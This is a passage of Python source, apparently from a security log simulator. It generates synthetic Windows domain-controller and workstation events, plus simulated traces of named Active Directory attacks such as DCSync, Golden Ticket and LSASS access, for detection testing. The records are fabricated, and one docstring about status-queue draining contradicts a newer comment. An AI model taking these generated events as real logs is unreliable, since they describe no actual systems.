            host, TargetDomainName="Builtin", SubjectDomainName=short)), "priv_group_add"
    if ev in ("OBJECT_ACCESS", "AUDITED_FILE_ACCESS"):
        # Scenario callers may pin the object; otherwise use the audited pool.
        obj = (context or {}).get("object_name")
        proc = (context or {}).get("process_name")
        if not obj:
            obj, default_proc = random.choice(_AUDITED_FILE_OBJECTS)
            proc = proc or default_proc
        proc = proc or "C:\\Windows\\explorer.exe"
        handle_id = "0x%x" % random.randint(0x100, 0xffff)
        process_id = "0x%x" % random.randint(0x200, 0xffff)
        logon_id = _new_logon_id()
        t = time.time()
        return ([json.dumps(_build_4656(user, config, object_type="File",
                                        object_name=obj, process_name=proc,
                                        access_mask=_ACCESS_MASK_READ,
                                        handle_id=handle_id, process_id=process_id,
                                        logon_id=logon_id, ts=t)),
                 json.dumps(_build_4663(user, config, object_type="File",
                                        object_name=obj, process_name=proc,
                                        access_mask=_ACCESS_MASK_READ,
                                        handle_id=handle_id, process_id=process_id,
                                        logon_id=logon_id,
                                        ts=t + random.uniform(0.01, 0.2)))],
                "object_access")
    # Dispatch to named threat generators
    _threat_dispatch = {
        "ROGUE_FOREST_TRUST":               _threat_rogue_forest_trust,
        "EXISTING_TRUST_SID_FILTER_DOWNGRADE": _threat_existing_trust_sid_filter_downgrade,
        "DCSHADOW":                         _threat_dcshadow,
        "GOLDEN_TICKET":                    _threat_golden_ticket,
        "MALICIOUS_GPO":                    _threat_malicious_gpo,
        "AS_REP_ROASTING":             _threat_as_rep_roasting,
        "ACCOUNT_LOCKOUT":                  _threat_account_lockout,
        "SUSPICIOUS_ACCOUNT_LOCKOUT":       _threat_suspicious_account_lockout,
        "DCSYNC":                           _threat_dcsync,
        "DMSA_PRIVESC":                 _threat_dmsa_privesc,
        "PRIV_GROUP_ADDITION":              _threat_priv_group_addition,
        "MACHINE_ACCOUNT_TO_DOMAIN_ADMINS": _threat_machine_account_to_domain_admins,
        "WIP_ADMINSDHOLDER_ACL_MODIFICATION": _threat_adminsdholder_acl_modification,
        "WIP_IRREGULAR_SERVICE_TGS":        _threat_irregular_service_tgs,
        "IRREGULAR_TGT_BURST":              _threat_irregular_tgt_burst,
        "SMS_ADMINS_ADDITION":              _threat_sms_admins_addition,
        "SMS_ADMINS_ADD_REMOVE":            _threat_sms_admins_add_remove,
        "WIP_SCCM_CONTAINER_RECON":         _threat_sccm_container_recon,
        "ESC4_TEMPLATE_MODIFICATION":       _threat_esc4_template_modification,
        "WIP_ESC4_TEMPLATE_MODIFICATION":   _threat_esc4_template_modification,
        "DNSHOSTNAME_SPOOFING":             _threat_dnshostname_spoofing,
        "SAMACCOUNTNAME_SPOOFING":          _threat_samaccountname_spoofing,
        "DELEGATION_CHANGE":                _threat_delegation_change,
        "NEW_MACHINE_DELEGATION":           _threat_new_machine_delegation,
        "MULTIPLE_SERVICE_TICKETS":         _threat_multiple_service_tickets,
        "PRIV_GROUP_ADD_REMOVE":            _threat_priv_group_add_remove,
        "PRIV_CERT_REQUEST":                _threat_priv_cert_request,
        "SUSPICIOUS_ACCOUNT_CREATION":      _threat_suspicious_account_creation,
        "MASS_ACCOUNT_DELETION":            _threat_mass_account_deletion,
        "SENSITIVE_PASSWORD_RESET":     _threat_sensitive_password_reset,
        "PASSWORD_NEVER_EXPIRES":       _threat_password_never_expires,
        "DEFAULT_ACCOUNT_ENABLED":          _threat_default_account_enabled,
        "DEFAULT_ACCOUNT_MASQUERADE":       _threat_default_account_masquerade,
        "LSASS_HANDLE_ACCESS":              _threat_lsass_handle_access,
        "ACCOUNT_ACCESS_REMOVAL":           _threat_account_access_removal,
        "WIP_MAILBOX_EXPORT":                   _threat_mailbox_export,
        "WIP_MAILBOX_EXPORT_LOG_REMOVAL":       _threat_mailbox_export_log_removal,
        "WIP_MAILBOX_CAS_CHANGE":               _threat_mailbox_cas_change,
        "PSEXEC_LATERAL":                   _threat_psexec_lateral,
        "REMOTE_SCHEDULED_TASK":            _threat_remote_scheduled_task,
        "SHARE_ENUMERATION":                _threat_share_enumeration,
        "MALICIOUS_SERVICE_INSTALL":        _threat_malicious_service_install,
        "SHADOW_CREDENTIALS":               _threat_shadow_credentials,
        "PKINIT_AUTH":                      _threat_pkinit_auth,
        "SID_HISTORY_INJECTION":            _threat_sid_history_injection,
        "ADFS_DKM_ACCESS":                  _threat_adfs_dkm_access,
        "WIP_KERBEROS_RELAY":                   _threat_kerberos_relay,
        "SPN_CLEARED":                      _threat_spn_cleared,
        "SUSPICIOUS_SAM_CHANGE":            _threat_suspicious_sam_change,
    }
    if ev in _threat_dispatch:
        result = _end_by_now(_threat_dispatch[ev](config, session_context))
        return (result, ev.lower()) if result else None
    return None


# Entry point (called by log_simulator.py on every tick)

def generate_log(config, scenario=None, scenario_event=None,
                 threat_level="Realistic", benign_only=False, context=None):
    """Generate one Windows event record (or batch of records).

    Returns:
      • str            — one JSON record
      • list[str]      — several JSON records (one per event)
      • (obj, name)    — scenario dispatch, or one whole worker threat: (result, name)
      • None           — no eligible Windows users, or nothing buffered by the
                         workers since the last call
    """
    global _BUILD_EVENT_OS_SUBTYPE
    session_context = (context or {}).get("session_context")

    # --- Scenario / story mode (always synchronous) ---
    if scenario_event:
        _BUILD_EVENT_OS_SUBTYPE = _get_os_subtype(config)
        return _generate_scenario_event(scenario_event, config, context)

    if scenario:
        return None

    # --- Nothing to do if there are no Windows users configured ---
    if not _get_windows_users(session_context):
        return None

    # --- Ambient generation: per-host worker threads ---
    # One worker per workstation, one for the DC and one for threats, all feeding the
    # queues drained below. (A single-threaded mode that drew from its own weight
    # table was removed 2026-10-20: the shipped config never used it, and keeping a
    # second table in step with the worker tables kept going wrong.)
    _ensure_orchestrator(config, session_context, threat_level, benign_only)
    # A whole threat first, returned on its own and labelled with its own name.
    # Labelling used to come from _status_queue and attach to whichever 50-event
    # batch happened to drain it, so a threat split across batches was labelled once
    # and counted approximately.
    try:
        threat_name, items = _threat_queue.get_nowait()
        return ((items if len(items) > 1 else items[0]), threat_name)
    except _queue_mod.Empty:
        pass
    # Take everything buffered at this moment. This used to stop at 50 events per
    # call -- with one call a second, a fixed 50 events/s ceiling on Windows that
    # silently discarded whatever the workers produced beyond it. Volume is now set
    # by the workers' own pacing (dc/wks_interval_multiplier in windows_events_
    # config), like every other module. The snapshot keeps one call finite while
    # backpressured workers refill the queue behind it.
    batch = _linux_kerberos_events(config)
    try:
        for _ in range(_output_queue.qsize()):
            batch.append(_output_queue.get_nowait())
    except _queue_mod.Empty:
        pass
    if not batch:
        return None
    return batch if len(batch) > 1 else batch[0]


def _linux_kerberos_events(config):
    """The DC's side of a Linux password logon (session_utils topic
    kerberos_password_logon, from the Linux Auth module): SSSD's krb5_child gets the user a
    TGT from the server's address (4768), then validates it with a ticket for the server's
    own host principal (4769, service CMH-xxx$)."""
    out = []
    dns = _get_dns_domain(config).lower()
    for k in _xfeed_take("kerberos_password_logon", "windows_events", limit=50):
        u = {"username": k["username"], "ip": k["client_ip"]}
        out.append(json.dumps(_build_4768(u, config, ip_override=k["client_ip"], encryption="0x12",
                                          ts=k["ts"])))
        if k.get("tgt_only"):       # kinit-style replay: a TGT and no validation ticket
            continue
        out.append(json.dumps(_build_4769(u, config, service_spn=f"host/{k['host'].lower()}.{dns}",
                                          encryption="0x12", ip_override=k["client_ip"],
                                          ts=k["ts"] + 0.02)))
    return out


# Per-host worker generation

# NOTE: these two tables ARE the ambient benign schedule -- _BENIGN_GENERATORS is only
# the name -> function map. A generator added there but to neither table never fires.
#
# The Windows event mix is deliberately code-only.  windows_events_config used to
# carry an "event_mix" block, but these workers never consulted it, so its benign
# weights were dead, and its threat keys named generators that no longer exist
# (brute_force, password_spray, rdp_bruteforce, ...) so every lookup fell through
# to the module default.  It was removed rather than repaired: the selectors below
# already default cleanly when the key is absent (both test suites ship configs
# with no event_mix and pass).  If you want config-tunable weights back, the
# workers must read the override the way _select_threat does --
# re-adding the config block alone will silently do nothing.
_DC_BENIGN_GENS = {
    "dc_kerberos_traffic":  15,
    "dc_directory_service":  8,
    "dc_service_activity":  10,
    "dc_self_logon":         8,
    # 1644 LDAP search diagnostics: ~1 in 46 DC draws, about the lab DC's real 2k/day.
    "dc_ldap_search":        1,
    # 4767 / 4725 are DC-emitted account-administration events.
    "account_unlock":        3,
    "account_disable":       1,
}

_WKS_BENIGN_GENS = {
    "interactive_logon":    18,
    "network_share_logon":  22,
    "workstation_unlock":   18,
    "logoff":               10,
    "service_logon":         6,
    "scheduled_task_logon":  4,
    "cached_logon":          2,
    "rdp_logon":             3,
    "sql_access":           10,
    "web_app_access":        8,
    "ldap_query":            6,
    "ntlm_validation":       4,
    "explicit_cred_runas":   1,
    "password_typo":         2,
    "process_creation":     30,
    "lateral_movement":      3,
    # 4656/4663 on SACL'd file objects -- workstation-side, via the file share.
    "audited_file_access":  12,
    # Per workstation worker (one draw a second): ~0.07 task and ~0.03 service
    # registrations per host per day -- a few a month. At weight 2/1 this was ~1,300
    # and ~440 per host per day.
    "scheduled_task_create": 0.00013,
    "service_install":       0.00006,
}


class _BenignRate:
    """Caps the COMBINED benign output of the DC and workstation workers at a total
    events/s -- the dashboard's rate for this module (set_event_interval). Until
    2026-10-21 the dashboard rate only set how often generate_log() drained the workers,
    so Windows ran at its config pacing (~480 events/s from 265 hosts) whatever the
    slider said: 0.1/s on the card was ~425 events/s on the wire.

    A worker builds its result first and then takes one token per event (a sequence may
    run the bucket into debt, so the average holds); it waits while the bucket is empty.
    rate None = no cap: config pacing only (CLI, training, direct callers). Threats are
    not capped -- the threat level times them, as in every other module."""

    def __init__(self):
        self.rate = None
        self._tokens = 0.0
        self._t = time.monotonic()
        self._cond = threading.Condition()

    def _refill(self, now):
        if self.rate:
            self._tokens = min(max(1.0, self.rate), self._tokens + (now - self._t) * self.rate)
        self._t = now

    def set_rate(self, rate):
        with self._cond:
            self._refill(time.monotonic())
            old = self.rate
            self.rate = rate if rate and rate > 0 else None
            self._tokens = min(self._tokens, max(1.0, self.rate or 1.0))
            self._cond.notify_all()
        if self.rate is not None and (old is None or self.rate < old / 2):
            _drop_scheduled_benign()

    def acquire(self, n, stop_event) -> bool:
        """Take *n* tokens, waiting while the bucket is empty, then wait while the release
        is running more than _MAX_RELEASE_LAG_S late. Without that bound a rate the
        process could not keep up with piled up due events that kept going out after the
        slider was lowered (10,000/s -> 0.5/s still emitted ~1,870/s). Lateness, not heap
        size: the heap also holds the not-yet-due tails of sequences, which are fine.
        False only when stopping."""
        if not self._take(n, stop_event):
            return False
        if self.rate is None:
            return True
        with _release_cond:
            while (_release_heap and _release_heap[0][0] < time.time() - _MAX_RELEASE_LAG_S
                   and not stop_event.is_set()):
                _release_cond.wait(timeout=0.5)
        return not stop_event.is_set()

    def _take(self, n, stop_event) -> bool:
        with self._cond:
            while not stop_event.is_set():
                if self.rate is None:
                    return True
                self._refill(time.monotonic())
                if self._tokens >= 1.0 or self._tokens >= n:
                    self._tokens -= n
                    return True
                self._cond.wait(timeout=min(1.0, (min(n, 1.0) - self._tokens) / self.rate))
        return False

    def pace(self, interval, n_workers):
        """A worker's sleep between draws: its config interval, shortened when the cap
        asks for more than n_workers draws per interval can make."""
        rate = self.rate
        if rate is None:
            return interval
        # 2x headroom: some draws produce nothing (a logoff with no open session).
        return min(interval, max(0.001, n_workers / (2 * rate)))


def _drop_scheduled_benign():
    """Discard benign events scheduled but not yet released. Sequences are released at
    their own timestamps, minutes ahead for some, so after a sharp rate cut the old rate
    kept going out (~3,800 scheduled events, ~7/s for minutes after 10,000/s -> 0.5/s).
    Threat events and activity-bus publishes are kept."""
    with _release_cond:
        kept = [e for e in _release_heap if e[2] is not None or _PUBLISH_KEY in e[4]]
        dropped = len(_release_heap) - len(kept)
        _release_heap[:] = kept
        heapq.heapify(_release_heap)
        _release_cond.notify_all()
    return dropped


_MAX_RELEASE_LAG_S = 2.0
_BENIGN_RATE = _BenignRate()
_N_BENIGN_WORKERS = 1        # DC + one per workstation, set by _ensure_orchestrator


def set_event_interval(interval):
    """Dashboard hook: this module's event_interval (seconds per event) becomes the cap
    on total Windows benign events per second. None or <= 0 removes the cap."""
    try:
        interval = float(interval)
    except (TypeError, ValueError):
        interval = 0.0
    _BENIGN_RATE.set_rate(1.0 / interval if interval > 0 else None)


def _dc_worker(config, session_context, interval, stop_event):
    """Background thread generating DC-specific benign events."""
    _DEFER_IDS.on = True
    stats = _worker_stats["dc"]
    gens = list(_DC_BENIGN_GENS.keys())
    weights = list(_DC_BENIGN_GENS.values())
    while not stop_event.is_set():
        try:
            choice = random.choices(gens, weights=weights, k=1)[0]
            fn = _BENIGN_GENERATORS[choice]
            result = fn(config, session_context)
            if result:
                items = result if isinstance(result, list) else [result]
                if not _BENIGN_RATE.acquire(len(items), stop_event):
                    return
                if not _schedule(items, stop_event):
                    return
                stats["events_generated"] += len(items)
                stats["last_event_time"] = time.time()
        except Exception as exc:
            _note_worker_error("dc", exc)
        stop_event.wait(timeout=_BENIGN_RATE.pace(interval, _N_BENIGN_WORKERS))


def _plan_endpoints(wcfg, hosts):
    """Split the Windows workstations into always-on core hosts and daily rotation slots.

    windows_events_config.endpoint_cap = {"active": N, "core": K}: at most N hosts generate
    on a given UTC day -- the first K in estate order (base-estate hosts, then new hires
    by start date) every day, and N-K slots filled each day by a deterministic draw from
    the remaining hosts whose user has started. At 5,000 users there are ~2,700 Windows
    workstations; one always-on thread each spread the module's events/s so thin that no
    host built a baseline, and cost a thread per machine. Hosts outside today's draw are
    simply switched off, as real machines are, and come back on later days.

    Returns (core host list, rotation slot count, rotation() -> today's host list)."""
    cap_cfg = wcfg.get("endpoint_cap") or {}
    try:
        cap = int(cap_cfg.get("active") or 0)
    except (TypeError, ValueError):
        cap = 0
    if cap <= 0 or len(hosts) <= cap:
        return list(hosts), 0, lambda: []

    base = sorted(h for h in hosts if not all(_is_new_hire(u) for u in hosts[h]))
    new = sorted((h for h in hosts if all(_is_new_hire(u) for u in hosts[h])),
                 key=lambda h: (_hire_day(hosts[h]), h))
    ordered = base + new
    core_n = max(0, min(int(cap_cfg.get("core", cap // 2) or 0), cap))
    core, pool = ordered[:core_n], ordered[core_n:]
    rot_n = cap - len(core)
    cache = {}
    lock = threading.Lock()

    def rotation():
        day = int(time.time() // 86400)
        with lock:
            if cache.get("day") != day:
                live = [h for h in pool if any(_is_onboarded(u) for u in hosts[h])]
                rng = random.Random(f"win-endpoint-rotation|{day}")
                cache["day"], cache["hosts"] = day, rng.sample(live, min(rot_n, len(live)))
            return cache["hosts"]

    return core, rot_n, rotation


def _hire_day(users):
    """Earliest start day among a host's users (0 for base-estate users)."""
    try:
        from modules import session_utils as _su_mod
    except ImportError:  # pragma: no cover
        import session_utils as _su_mod
    return min((_su_mod._USER_START.get(u, 0) for u in users), default=0)


def _wks_worker(config, resolve, stats_key, interval, stop_event):
    """Background thread generating workstation-specific benign events.

    resolve() returns (hostname, scoped_ctx) for the host this worker serves right now, or
    None while it has none (a new hire's machine before their start date, or a rotation
    slot with no host today). Asked every iteration, so a rotation slot moves to its next
    host when the UTC day changes."""
    _DEFER_IDS.on = True
    stats = _worker_stats[stats_key]
    gens = list(_WKS_BENIGN_GENS.keys())
    weights = list(_WKS_BENIGN_GENS.values())
    hostname = stats_key
    while not stop_event.is_set():
        try:
            served = resolve()
            if served is None:
                _DC_TLS.dc = None
                stop_event.wait(timeout=60)
                continue
            hostname, scoped_ctx = served
            _DC_TLS.dc = next((d for d in (_site_dc(u) for u in scoped_ctx) if d), None)
            choice = random.choices(gens, weights=weights, k=1)[0]
            fn = _BENIGN_GENERATORS[choice]
            result = fn(config, scoped_ctx)
            if result is None:
                stop_event.wait(timeout=_BENIGN_RATE.pace(interval, _N_BENIGN_WORKERS))
                continue
            items = result if isinstance(result, list) else [result]
            if not _BENIGN_RATE.acquire(len(items), stop_event):
                return
            if not _schedule(items, stop_event):
                return
            stats["events_generated"] += len(items)
            stats["last_event_time"] = time.time()
        except Exception as exc:
            _note_worker_error(f"wks:{hostname}", exc)
        stop_event.wait(timeout=_BENIGN_RATE.pace(interval, _N_BENIGN_WORKERS))


def _threat_worker(config, session_context, threat_level, interval, stop_event):
    """Background thread that fires threats on a cadence."""
    global last_threat_event_time
    _DEFER_IDS.on = True
    stats = _worker_stats["threats"]
    threat_interval = _get_threat_interval(threat_level, config)

    while not stop_event.is_set():
        try:
            current_time = time.time()
            should_fire = False
            with _STATE_LOCK:
                # An interval of 0 ("Insane") means no spacing: fire on every tick. This
                # used to require interval > 0, so Insane fired NO threats in parallel
                # mode -- every other module special-cases Insane before that test, this
                # worker did not. A tick is base interval x threat_interval_multiplier.
                if threat_interval <= 0 or (current_time - last_threat_event_time) > threat_interval:
                    last_threat_event_time = current_time
                    should_fire = True

            if should_fire:
                result, threat_name = _select_threat(config, session_context)
                if result:
                    items = result if isinstance(result, list) else [result]
                    # Released at its own timestamps; the first chunk carries the name.
                    if not _schedule(items, stop_event, threat_name=threat_name):
                        return
                    stats["events_generated"] += len(items)
                    stats["last_event_time"] = time.time()
                    stats["last_fired"] = threat_name
                    with _STATE_LOCK:
                        _recent_threats.append({"name": threat_name,
                                                "event_count": len(items),
                                                "timestamp": current_time})
                    try:
                        _status_queue.put_nowait({
                            "type": "threat_fired",
                            "name": threat_name,
                            "event_count": len(items),
                            "timestamp": current_time,
                        })
                    except _queue_mod.Full:
                        # Status queue is advisory (dashboard "threat fired"
                        # badge); the events themselves already went out.
                        pass
        except Exception as exc:
            _note_worker_error("threats", exc)
        stop_event.wait(timeout=interval)


def _ensure_orchestrator(config, session_context, threat_level, benign_only):
    """Start worker threads on first call. Subsequent calls are no-ops.

    The workers carry the calling thread's Bad User focus (session_utils.carry_focus), so
    their identity pickers name the target too. Threads start with an empty context, so
    without it the focus stopped at the calling thread."""
    global _orchestrator_started, _BUILD_EVENT_OS_SUBTYPE, _output_queue, _threat_queue
    global _N_BENIGN_WORKERS
    with _orchestrator_lock:
        if _orchestrator_started:
            return
        _orchestrator_started = True

    _BUILD_EVENT_OS_SUBTYPE = _get_os_subtype(config)

    base_interval = config.get("base_event_interval_seconds", 1.0)
    wcfg = _cf(config)

    # Buffer sizes come from config. They are not throughput caps -- workers wait when a
    # buffer is full (_put_backpressured) and the drain takes everything buffered -- they
    # only bound how much is held in memory between generation and delivery.
    _output_queue = _queue_mod.Queue(maxsize=max(1, int(wcfg.get("output_queue_size", 1000))))
    _threat_queue = _queue_mod.Queue(maxsize=max(1, int(wcfg.get("threat_queue_size", 100))))

    # Group users by hostname
    hosts: dict[str, list[str]] = {}
    for uname, prof in (session_context or {}).items():
        if (prof.get("primary_os_type") or "").lower() == "windows":
            hostname = prof.get("primary_hostname", "")
            if hostname:
                hosts.setdefault(hostname, []).append(uname)

    core, rot_n, rotation = _plan_endpoints(wcfg, hosts)

    # Initialize per-worker stats
    _worker_stats["dc"] = {"events_generated": 0, "last_event_time": 0}
    _worker_stats["threats"] = {"events_generated": 0, "last_event_time": 0, "last_fired": None}
    _N_BENIGN_WORKERS = 1 + len(core) + rot_n
    for hostname in core:
        _worker_stats[hostname] = {"events_generated": 0, "last_event_time": 0}
    for i in range(rot_n):
        _worker_stats[f"rotating-{i:03d}"] = {"events_generated": 0, "last_event_time": 0}

    # DC worker
    dc_interval = base_interval * wcfg.get("dc_interval_multiplier", 0.5)
    threading.Thread(
        target=_carry_focus(_dc_worker),
        args=(config, session_context, dc_interval, _workers_stop),
        daemon=True, name="logsim-win-dc",
    ).start()

    # Per-workstation workers: one per core host, plus the rotation slots
    wks_interval = base_interval * wcfg.get("wks_interval_multiplier", 1.0)

    def _fixed(hostname, scoped_ctx):
        def resolve():
            return (hostname, scoped_ctx) if any(_is_onboarded(u) for u in scoped_ctx) else None
        return resolve

    def _slot(i):
        def resolve():
            today = rotation()
            if i >= len(today):
                return None
            h = today[i]
            return h, {u: session_context[u] for u in hosts[h]}
        return resolve

    for hostname in core:
        scoped_ctx = {u: session_context[u] for u in hosts[hostname]}
        threading.Thread(
            target=_carry_focus(_wks_worker),
            args=(config, _fixed(hostname, scoped_ctx), hostname, wks_interval, _workers_stop),
            daemon=True,
            name=f"logsim-win-{hostname.split('.')[0]}",
        ).start()
    for i in range(rot_n):
        threading.Thread(
            target=_carry_focus(_wks_worker),
            args=(config, _slot(i), f"rotating-{i:03d}", wks_interval, _workers_stop),
            daemon=True,
            name=f"logsim-win-rot{i:03d}",
        ).start()

    # Release thread: hands scheduled events out at their timestamps (ids assigned then)
    threading.Thread(
        target=_releaser, args=(_workers_stop,),
        daemon=True, name="logsim-win-release",
    ).start()

    # Threat worker (skipped in benign-only mode)
    if not benign_only:
        threat_interval = base_interval * wcfg.get("threat_interval_multiplier", 2.0)
        threading.Thread(
            target=_carry_focus(_threat_worker),
            args=(config, session_context, threat_level, threat_interval, _workers_stop),
            daemon=True, name="logsim-win-threats",
        ).start()


# Public API for Flask UI status

def get_worker_stats() -> dict:
    """Returns current parallel-mode worker stats for the Flask dashboard."""
    return {
        **_worker_stats,
        "queue_depth": _output_queue.qsize(),
        "parallel_active": _orchestrator_started,
        # Cap on total benign events per second (None = no cap), shared by every
        # benign worker: the dashboard needs it to tell a slow fleet from a stalled one.
        "benign_rate": _BENIGN_RATE.rate,
    }


def get_recent_threats(max_items: int = 10) -> list:
    """Most-recent threats fired, newest last.  Non-destructive.

    Use this for dashboards/telemetry.  get_status_events() below drains the
    queue generate_log() depends on and must not be used for observation.
    """
    with _STATE_LOCK:
        return list(_recent_threats)[-max_items:]


def get_status_events(max_items: int = 20) -> list:
    """Drain status queue for Flask UI (threat-fired notifications, etc.).

    WARNING: destructive, and generate_log() already drains this queue to label
    its returned batch with the threat that fired.  Calling this concurrently
    steals that label and the threat is under-counted.  Prefer
    get_recent_threats().
    """
    events = []
    try:
        while len(events) < max_items:
            events.append(_status_queue.get_nowait())
    except _queue_mod.Empty:
        pass
    return events
